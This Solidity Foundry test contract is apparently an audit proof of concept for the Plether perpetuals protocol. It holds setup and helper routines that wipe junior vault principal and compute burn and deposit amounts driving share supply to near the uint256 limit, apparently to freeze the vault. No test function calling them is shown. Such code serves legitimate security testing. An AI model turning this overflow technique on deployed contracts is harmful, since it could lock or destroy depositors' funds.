// SPDX-License-Identifier: AGPL-3.0
pragma solidity 0.8.35;
import "target/perps/test/perps/BasePerpTest.sol";
import "target/perps/test/utils/LegacyOrderRouterHarness.sol";
import "@plether/perps/CfdOrderPolicyEvaluator.sol";
import "@plether/perps/CfdTypes.sol";
import "@plether/perps/OrderLifecycleBook.sol";
import "@plether/perps/OrderRouter.sol";
import "@plether/perps/OrderRouterExecutionSidecar.sol";
import "@plether/perps/OrderRouterLiquidationBatchSidecar.sol";
import "@plether/perps/OrderV3Types.sol";
import {Math} from "@openzeppelin/contracts/utils/math/Math.sol";
contract JuniorVpiSupplyOverflowFreezePoCTest is BasePerpTest {
address internal constant AMPLIFIER = address(0xA11CE);
address internal constant VICTIM = address(0xB0B);
address internal constant LOSER = address(0xF1A1);
address internal constant CYCLER = address(0xC1C1E);
uint256 internal constant SEED = 1e6;
uint256 internal constant SENIOR = 10_000_000e6;
uint256 internal constant JUNIOR = 2_500_000e6;
uint256 internal constant ONE = 1e8;
uint256 internal constant DEPOSIT = 10e6;
uint256 internal constant TERMINAL_BASIN_WIDTH = 1_000;
function _initialJuniorSeedDeposit() internal pure override returns (uint256) { return SEED; }
function _initialSeniorSeedDeposit() internal pure override returns (uint256) { return SEED; }
function _initialJuniorDeposit() internal pure override returns (uint256) { return JUNIOR - SEED; }
function _initialSeniorDeposit() internal pure override returns (uint256) { return SENIOR - SEED; }
function _deployLegacyOrderRouter(address engine_, address engineLens_, address pool_, address oracle_)
internal
override
returns (LegacyOrderRouterHarness deployedRouter)
{
policyEvaluator = new CfdOrderPolicyEvaluator();
orderExecutionSidecar = new OrderRouterExecutionSidecar();
address predicted = vm.computeCreateAddress(address(this), vm.getNonce(address(this)) + 2);
OrderLifecycleBook lifecycleBook = new OrderLifecycleBook(predicted, engine_, address(clearinghouse), pool_);
OrderRouterLiquidationBatchSidecar keeperSidecar = new OrderRouterLiquidationBatchSidecar(predicted);
OrderRouter productionRouter = new OrderRouter(
engine_, engineLens_, pool_, oracle_, address(keeperSidecar), address(policyEvaluator),
address(orderExecutionSidecar), address(lifecycleBook)
);
assertEq(address(productionRouter), predicted);
deployedRouter = LegacyOrderRouterHarness(payable(address(productionRouter)));
}
function _riskParams() internal pure override returns (CfdTypes.RiskParams memory params) {
params = CfdTypes.RiskParams({
vpiFactor: 0.01e18,
maxSkewRatio: 0.4e18,
maintMarginBps: 10,
initMarginBps: 20,
fadMarginBps: 300,
baseCarryBps: 500,
minBountyAssets: 1e6,
bountyBps: 10,
keeperShareBps: 5000,
protocolShareBps: 0
});
}
function _couponWipeJunior() internal {
uint256 sharesBefore = juniorVault.totalSupply();
uint256 start = vm.getBlockTimestamp();
uint256 checkpoints;
uint256 checkpointClaims;
while (pool.juniorPrincipal() != 0) {
uint256 principalBefore = pool.juniorPrincipal();
uint256 requestId = _seniorRedeem();
vm.warp(vm.getBlockTimestamp() + 90 days);
_settleFresh();
checkpointClaims += seniorVault.claimableRedeemAssets(requestId, address(this));
assertEq(juniorVault.totalSupply(), sharesBefore);
assertLt(pool.juniorPrincipal(), principalBefore);
checkpoints++;
assertLe(checkpoints, 12);
}
assertEq(pool.juniorPrincipal(), 0);
emit log_named_uint("coupon-only wipe seconds", vm.getBlockTimestamp() - start);
emit log_named_uint("coupon checkpoints", checkpoints);
emit log_named_decimal_uint("checkpoint Senior claims", checkpointClaims, 6);
for (uint256 i; i < 16 && (engine.isOracleFrozen() || engine.isFadWindow()); ++i) {
vm.warp(vm.getBlockTimestamp() + 6 hours);
}
assertFalse(engine.isOracleFrozen());
assertFalse(engine.isFadWindow());
}
function _cycleRevenue() internal {
uint256 rawBefore = pool.rawAssets();
_order(CYCLER, CfdTypes.Side.LONG, 1100e18, 40e6, ONE, false, ONE);
_order(CYCLER, CfdTypes.Side.LONG, 1100e18, 0, type(uint256).max, true, ONE + 10_000);
assertGt(pool.rawAssets(), rawBefore);
assertEq(engine.terminalNavSnapshot().hasOpenPositions, false);
}
function _recover(uint256 targetLoss) internal {
uint256 wholeDollars = (targetLoss + 1e6 - 1) / 1e6;
uint256 size = wholeDollars * 100e18;
uint256 notional = wholeDollars * 100e6;
uint256 margin = targetLoss + notional / 20 + 10e6;
_fundTrader(LOSER, margin + 2e6);
_order(LOSER, CfdTypes.Side.SHORT, size, margin, ONE, false, ONE);
_order(LOSER, CfdTypes.Side.SHORT, size, 0, 0, true, 99_000_000);
}
function _order(
address account,
CfdTypes.Side side,
uint256 size,
uint256 margin,
uint256 target,
bool close,
uint256 price
) internal {
uint256 window = router.maxExecutionWindowSeconds();
OrderV3Types.ExecutionBounds memory bounds;
bounds.submitBy = uint64(block.timestamp + window);
bounds.executionWindowSeconds = uint32(window);
bounds.allowedExecutionModes = 7;
bounds.expectedConfigHash = router.lifecycleBook().currentExecutionConfigHash();
bounds.maxExecutionBountyAssets = type(uint256).max;
bounds.maxExecutionNotionalAssets = type(uint256).max;
bounds.maxGrossAccountDebitAssets = type(uint256).max;
bounds.maxActionChargeAssets = type(uint256).max;
bounds.maxExplicitFeesAssets = type(uint256).max;
bounds.maxPostPositionSize = type(uint256).max;
bounds.maxPostLeverageBps = type(uint32).max;
OrderV3Types.OrderRequest memory request = OrderV3Types.OrderRequest({
clientOrderId: keccak256(abi.encode(account, router.nextCommitId())),
side: side,
sizeDelta: size,
marginDelta: margin,
targetPrice: target == 0 ? ((side == CfdTypes.Side.LONG) == close ? type(uint256).max : 1) : target,
isClose: close,
bounds: bounds
});
vm.prank(account);
uint64 id = router.commitOrder(request);
router.executeOrder(id, _mockPythUpdateData(price));
}
function _juniorDeposit(address account, uint256 assets) internal returns (uint256 requestId) {
settlementToken.mint(account, assets);
vm.startPrank(account);
settlementToken.approve(address(juniorVault), assets);
requestId = juniorVault.requestDeposit(assets, account, account);
vm.stopPrank();
}
function _seniorRedeem() internal returns (uint256) {
return seniorVault.requestRedeem(seniorVault.convertToShares(10e6), address(this), address(this));
}
function _warpCouponPast(uint256 assets) internal {
uint256 numerator = assets * 10_000 * 31_536_000;
uint256 denominator = pool.seniorPrincipal() * pool.seniorRateBps();
vm.warp(block.timestamp + (numerator + denominator - 1) / denominator + 1);
}
function _mature(uint256 requestId) internal {
uint256 activation = juniorVault.depositEpochStart(requestId);
if (block.timestamp < activation) {
vm.warp(activation);
}
}
function _settleFresh() internal {
_settleLpEpochForTest();
}
function _postDepositSupply(uint256 supply,uint256 principal,uint256 assets) internal pure returns(uint256) {
uint256 minted=Math.mulDiv(assets,supply+1_000,principal+1,Math.Rounding.Floor);
return minted>type(uint256).max-supply?type(uint256).max:supply+minted;
}
function _findTerminalTuning(uint256 supply,uint256 principalAtBurn,uint256 nextCoupon)
internal pure returns(uint256 burnShares,uint256 depositAssets,uint256 terminalSupply) {
uint256 target=type(uint256).max-500;
for(uint256 payout=1;payout<=128;++payout) {
if(principalAtBurn<=payout+nextCoupon) break;
uint256 principal=principalAtBurn-payout-nextCoupon;
uint256 low=Math.mulDiv(payout,supply+1_000,principalAtBurn+1,Math.Rounding.Ceil);
uint256 high=Math.mulDiv(payout+1,supply+1_000,principalAtBurn+1,Math.Rounding.Ceil)-1;
uint256 base=Math.mulDiv(type(uint256).max-supply,principal+1,supply+1_000,Math.Rounding.Ceil);
for(uint256 extra;extra<1_024;++extra) {
uint256 assets=base+extra;
uint256 lo=low;
uint256 hi=high;
while(lo<hi) {
uint256 mid=lo+(hi-lo)/2;
if(_terminalSupply(supply-mid,principal,assets)>target) lo=mid+1;
else hi=mid;
}
uint256 result=_terminalSupply(supply-lo,principal,assets);
if(result<=type(uint256).max&&result>type(uint256).max-TERMINAL_BASIN_WIDTH) return(lo,assets,result);
}
}
revert("no terminal tuning");
}
function _terminalSupply(uint256 supply,uint256 principal,uint256 assets) internal pure returns(uint256) {
uint256 minted=Math.mulDiv(assets,supply+1_000,principal+1,Math.Rounding.Floor);
return minted>type(uint256).max-supply?type(uint256).max:supply+minted;
}
}
